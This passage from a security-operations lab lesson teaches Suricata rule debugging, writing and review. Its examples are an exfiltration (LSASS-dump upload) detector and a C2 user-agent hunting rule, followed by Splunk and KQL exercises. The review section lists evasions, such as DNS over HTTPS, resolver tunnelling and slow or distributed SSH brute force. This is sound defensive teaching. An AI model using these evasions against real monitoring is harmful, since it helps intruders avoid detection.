12/09/2026-10:16:31.665950  [**] [1:9000009:2] LAB Large upload to the internet (>1 MB from client in one connection) [**] [Classification: Potential Corporate Privacy Violation] [Priority: 1] {TCP} 10.10.20.57:53297 -> 203.0.113.66:80
```

Splunk:

```
_time                          src_ip       dest_ip       dest_port  alert.signature
-----------------------------  -----------  ------------  ---------  ----------------------------------------------------------------------
2026-12-09T10:16:31.665+00:00  10.10.20.57  203.0.113.66  80         LAB Large upload to the internet (>1 MB from client in one connection)
```

**What just happened.** Read git's output bottom-up: commit `7426bb7` **added** (`+`) rev 1, an `http`
rule with `http.method; content:"POST"; stream_size:client,>,1000000`. Commit `44b9e6c` **removed** (`-`)
it and **added** rev 2, a **`tcp`** rule on ports 80, 8080 and 443 with `stream_size:client,>,1000000` and
no HTTP keywords.

Rev 1 is valid syntax: run on this capture with only that rule, Suricata loads it
(`1 rules successfully loaded, 0 rules failed`) and raises **0 alerts**. Rev 2 matches the moment the client
side of the stream passes 1 MB.

It fired **once**: **10.10.20.57 -> 203.0.113.66:80 at 10:16:31**, the 3.2 MB LSASS-dump upload you found
in Zeek (lesson 05, Step 9). `[1:9000009:2]` in fast.log confirms it was **rev 2**.

The network test (`tests/test_network.py::test_every_lab_suricata_rule_fires`) caught this. Without a
test, a rule that never fires looks exactly like a rule with nothing to find. `.\lab lesson start 06`
already ran Suricata with the current rules. If you ever change `lab.rules`, re-run Suricata with
`.\lab network --no-rita` (Step 10 does this).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `git log -p -- detections/suricata/lab.rules` | History of one file; `-p` shows each change (the patch). `--` separates options from file names. |
| `\| Select-String -Pattern "..."` | Keeps only lines matching the regex. |
| `^commit\|^Date` | Lines that start with `commit` or `Date`. `^` = start of line, `\|` = or. |
| `^[-+]alert.*9000009` | Removed (`-`) or added (`+`) rule lines that mention 9000009. |
| `-Pattern ':9000009:'` | In fast.log, the SID appears as `[1:9000009:rev]`. |
| `ForEach-Object Line` | Prints just the matching line (without the file name and line number). |
| Rule: `alert tcp ... [80,8080,443]` | A TCP rule, only to these destination ports. |
| Rule: `stream_size:client,>,1000000` | True once the client has sent more than 1,000,000 bytes in this stream. |

**How this leads to the next step.** You can read, tune and debug rules. Last skill: write one, run it
on the capture and count its alerts.

---

### Step 10 - Write your own rule (SID 9000020)

**The idea.** The C2 check-in rule only matches `/api/v2/telemetry`. If the malware used another path,
it would miss it. A broader **hunting** rule: alert on **any** HTTP request from inside to the internet
whose user agent contains `MSIE 8.0`, at most once per host per hour, tagged with ATT&CK **T1071.001**.

**What we're going to do.** Add the rule to `lab.rules`, re-run Suricata on the capture with
`.\lab network --no-rita`, and count the new alerts from PowerShell.

**Do it.**

1. In PowerShell, in `C:\Users\omara\soc-lab`, open the rules file:

   ```powershell
   code detections\suricata\lab.rules
   ```

2. In **VS Code** (not in PowerShell), go to the end of the file, add an empty line, then paste this rule
   as **one single line**:

   ```
   alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB Legacy MSIE 8.0 user agent to the internet"; flow:established,to_server; http.user_agent; content:"MSIE 8.0"; threshold:type limit, track by_src, count 1, seconds 3600; classtype:bad-unknown; sid:9000020; rev:1; metadata:mitre_technique_id T1071.001, mitre_tactic_name Command_And_Control;)
   ```

   Save with **Ctrl+S**.

3. Back in PowerShell, re-run Zeek and Suricata on the capture (this takes a few minutes; wait until
   the prompt comes back):

   ```powershell
   .\lab network --no-rita
   ```

4. Count the new rule's alerts and look at the first three:

   ```powershell
   (Select-String -Path data\out\network\suricata\eve.json -Pattern '"signature_id":9000020').Count
   Select-String -Path data\out\network\suricata\fast.log -Pattern ':9000020:' | Select-Object -First 3 | ForEach-Object Line
   ```

**What you should see.** The count, then three fast.log lines:

```
15
12/09/2026-09:32:05.154670  [**] [1:9000020:1] LAB Legacy MSIE 8.0 user agent to the internet [**] [Classification: Potentially Bad Traffic] [Priority: 2] {TCP} 10.10.20.57:51564 -> 203.0.113.66:80
12/09/2026-10:33:01.789833  [**] [1:9000020:1] LAB Legacy MSIE 8.0 user agent to the internet [**] [Classification: Potentially Bad Traffic] [Priority: 2] {TCP} 10.10.20.57:51689 -> 203.0.113.66:80
12/09/2026-11:33:35.035998  [**] [1:9000020:1] LAB Legacy MSIE 8.0 user agent to the internet [**] [Classification: Potentially Bad Traffic] [Priority: 2] {TCP} 10.10.20.57:51815 -> 203.0.113.66:80
```

If you get **0**, check that the rule loaded: `Select-String data\out\network\suricata\suricata.log -Pattern "error"`.
The most common cause is a rule split over two lines, or a missing `;`.

**What just happened.** **15 alerts**: the first at **09:32:05** from 10.10.20.57, then one each time a
new 3,600-second window opens (10:33, 11:33, ... 23:39). `threshold: type limit` counts from the first
alert of each window, not from clock hours, which is why the minutes drift. Compare with 865 alerts for
9000001: the same threat, about 60 times quieter.

Three things to know:
- `.\lab network` rewrote the files in `data\out\network\`. Splunk and Kusto still hold the old data until
  you reload them (`.\lab load splunk --force`, `.\lab load kusto`).
- Every lab rule must fire, so `tests/test_network.py` now also requires 9000020 to fire. It does.
- To undo the change: `git checkout -- detections/suricata/lab.rules`, then `.\lab network --no-rita` again.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `alert http $HOME_NET any -> $EXTERNAL_NET any` | HTTP from inside to the internet. |
| `msg:"LAB Legacy MSIE 8.0 user agent to the internet"` | The alert text. |
| `flow:established,to_server` | Client-to-server, established sessions. |
| `http.user_agent; content:"MSIE 8.0"` | The user agent contains `MSIE 8.0`. No URI condition: any path. |
| `threshold:type limit, track by_src, count 1, seconds 3600` | At most 1 alert per source IP per hour. |
| `classtype:bad-unknown` | Category "Potentially Bad Traffic", severity 2. |
| `sid:9000020; rev:1` | A new SID in the lab range, first version. |
| `metadata:mitre_technique_id T1071.001, ...` | ATT&CK tag: Application Layer Protocol: Web Protocols. |
| `.\lab network --no-rita` | Re-runs Zeek and Suricata on `lab.pcap` with the current rules; skips RITA. |
| `'"signature_id":9000020'` | The text each 9000020 alert line in EVE contains. |
| `Select-Object -First 3` | Keep the first three matches. |

**How this leads to the next step.** Writing a rule is half the job. The other half is reviewing it:
what will it wrongly flag, and how could an attacker slip past it?

---

### Step 11 - Think like a rule reviewer

**The idea.** Every rule has **false positives** (good activity it flags) and **evasions** (bad
activity it misses). A reviewer names both before a rule goes live. 9000005 alerts when an internal host
sends DNS to any resolver other than DC01. 9000008 alerts on 30+ SSH connection attempts (SYN packets)
from one source in 60 seconds.

**What we're going to do.** Reason about both rules, then use Zeek's connection log to see why none of
the internet SSH scanners triggered 9000008.

**Do it.** In the Splunk search bar (All time), count SSH connections per source per minute:

```spl
`zeek(conn)` id.resp_p=22 local_orig=false
| bin _time span=60s
| stats count by id.orig_h _time
| stats max(count) AS max_per_minute sum(count) AS total by id.orig_h
| sort - max_per_minute
```
<!-- expect: 198.51.100.23; 67; 412 -->

**What you should see.**

```
id.orig_h       max_per_minute  total
--------------  --------------  -----
198.51.100.23   67              412
103.236.98.21   6               6
45.99.24.156    5               5
61.177.53.159   5               5
141.188.208.49  4               4
185.213.25.232  3               3
61.206.52.30    3               3
```

**What just happened.** The brute-forcer peaked at **67 connections in one minute** (412 in total, in about
6 minutes). The internet scanners made **3-6 attempts each**, far below 30 in 60 seconds. That is the
intended trade-off: background noise stays quiet, a determined brute force stands out. (`bin` uses fixed
clock minutes, Suricata counts from the first SYN, so the numbers are close but not identical.)

The review:

- **9000005 (non-corporate DNS resolver).**
  False positives: a laptop on a home or hotel network before the VPN connects; a developer's VM using
  8.8.8.8; an appliance with a hard-coded resolver.
  Evasion: DNS over HTTPS (port 443, looks like web traffic), or tunnelling **through** the corporate
  resolver (DC01 forwards the queries: slower, but this rule stays silent).
- **9000008 (30+ SSH SYNs in 60 s).**
  False positives: a monitoring system or an Ansible run opening many SSH sessions; a NAT gateway hiding
  many users behind one IP.
  Evasion: go slow (one guess every few seconds), or spread the guesses across many source IPs.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `` `zeek(conn)` id.resp_p=22 local_orig=false `` | Connections to port 22 that came from outside. |
| `bin _time span=60s` | Rounds each event's time down to its minute, so events in the same minute share a `_time`. |
| `stats count by id.orig_h _time` | Connections per source per minute. |
| `stats max(count) AS max_per_minute sum(count) AS total by id.orig_h` | Per source: the busiest minute, and the total. |
| `sort - max_per_minute` | Busiest first. |

**How this leads to the next step.** Signatures catch what someone already described. The C2 beacon was
caught only because someone wrote 9000001. Lesson 07 hunts for beacons **without** a signature, by their
timing, with RITA.

---

## What you learned

- Suricata writes `eve.json` (every event, one JSON per line, with an `event_type`) and `fast.log` (one
  line per alert). The lab loads EVE into Splunk (`index=suricata`, `` `suricata_alerts` ``) and Kusto
  (`Suricata_CL`).
- 950 alerts: **896 from the 9 lab rules** (SIDs 9000001-9000009, all fire) and 54 from 15 ET Open rules.
  ET `SCAN`/`EXPLOIT`/`MALWARE` read as verdicts, `INFO`/`HUNTING`/`POLICY` as context. ET Open missed the C2.
- A rule is a header (`action proto src port -> dst port`) plus options; sticky buffers (`http.uri;`,
  `http.user_agent;`, `file.data;`) say where `content` must match. Severity 1 = high.
- `threshold: type limit, track by_src` turns 865 alerts into a handful; the protocol logs keep the detail.
- `flow_id` ties alerts from the same connection; `file.data` sees the body after decompression.
- An `http` rule is evaluated at the headers, so byte counts (`stream_size`) belong in a `tcp` rule:
  the SID 9000009 lesson, caught by a test.
- Write a rule on one line, bump `rev` on every change, re-run with `.\lab network --no-rita`, and review
  every rule for false positives and evasions.

## Practice on your own

**Challenge 1.** In KQL, how many alerts are there per severity? Which rule makes up most of the
high-severity alerts?

<details><summary>Answer</summary>

```kql
Suricata_CL
| where event_type == "alert"
| summarize Alerts = count() by alert_severity
| order by alert_severity asc
```
<!-- expect: 907; 25; 18 -->

Severity 1: 907, severity 2: 25, severity 3: 18. 865 of the 907 high alerts are the C2 check-in rule
9000001 (Step 2). One noisy rule can drown everything else: another reason to threshold it.
</details>

**Challenge 2.** When did the DNS-tunnel rule 9000004 fire? The tunnel ran from 11:20 to 11:48 with 636
queries: why only three alerts? (Look at the rule in `lab.rules`.)

<details><summary>Answer</summary>

```spl
`suricata_alerts` alert.signature_id=9000004 | table _time src_ip dest_ip alert.signature
```
<!-- expect: 10.10.10.20; 203.0.113.53 -->

At 11:20:00, 11:30:03 and 11:40:03, all 10.10.10.20 -> 203.0.113.53. The rule has
`threshold:type limit, track by_src, count 1, seconds 600`: at most one alert per source every 10 minutes.
28 minutes of tunnel = 3 windows = 3 alerts.
</details>

**Challenge 3.** Suricata also logs files it sees (`event_type=fileinfo`). Did it see `msteamsupd.exe`,
and does its size match what Zeek reported in lesson 05?

<details><summary>Answer</summary>

```spl
index=suricata event_type=fileinfo "msteamsupd.exe" | table _time src_ip dest_ip fileinfo.filename fileinfo.size
```
<!-- expect: /dl/msteamsupd.exe; 12152 -->

Yes: 09:31:46, from 203.0.113.80 to 10.10.20.57, `/dl/msteamsupd.exe`, **12,152 bytes**, the same size as
Zeek's `seen_bytes`. Two sensors, same file.
</details>

## Clean up

When you finish, run in PowerShell in `C:\Users\omara\soc-lab`:

```powershell
.\lab lesson stop 06
```

This stops lesson 06's services, resets the lesson's state and frees memory. Your data is kept, so the
next start is quick. To also delete the stored data, so the next `.\lab lesson start 06` rebuilds
everything from scratch, add `--wipe`:

```powershell
.\lab lesson stop 06 --wipe
```

Check with `.\lab status` that the containers are gone. (If you added SID 9000020 in Step 10, it stays in
`lab.rules` until you remove it; see Step 10 for how to undo it.)

## Next lesson: [07 - RITA beacon hunting](07-rita-beacon-hunting.md)
